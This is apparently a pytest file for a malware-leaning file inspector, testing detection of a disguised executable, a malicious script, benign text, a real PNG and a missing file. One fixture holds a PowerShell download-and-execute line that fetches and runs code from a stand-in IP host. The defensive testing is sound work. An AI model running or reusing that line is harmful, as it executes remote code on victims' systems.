from file_inspector import inspect_file


def test_disguised_executable_detected_by_content(tmp_path):
    f = tmp_path / 'invoice.pdf'            # named like a document...
    f.write_bytes(b'MZ\x90\x00' + b'\x00' * 256)  # ...but real PE executable header
    r = inspect_file(f)
    assert r['readable'] and r['severity'] == 'high'
    assert r['type'].startswith('Windows executable')
    assert any('executable' in item.lower() for item in r['findings'])
    assert len(r['sha256']) == 64


def test_malicious_script_content(tmp_path):
    f = tmp_path / 'update.ps1'
    f.write_bytes(b'$x = Invoke-Expression (New-Object Net.WebClient).DownloadString("http://1.2.3.4/a")')
    r = inspect_file(f)
    assert r['severity'] == 'high'
    assert r['findings']


def test_benign_text_is_info(tmp_path):
    f = tmp_path / 'notes.txt'
    f.write_text('Meeting notes for tomorrow at 10 am. Please bring the project report.')
    r = inspect_file(f)
    assert r['readable'] and r['severity'] == 'info' and not r['findings']


def test_real_png_not_flagged(tmp_path):
    f = tmp_path / 'logo.png'
    f.write_bytes(b'\x89PNG\r\n\x1a\n' + b'\x00' * 100)
    r = inspect_file(f)
    assert r['severity'] == 'info' and r['type'] == 'PNG image'


def test_missing_file_is_unreadable(tmp_path):
    r = inspect_file(tmp_path / 'does_not_exist.bin')
    assert r['readable'] is False and r['severity'] == 'info'
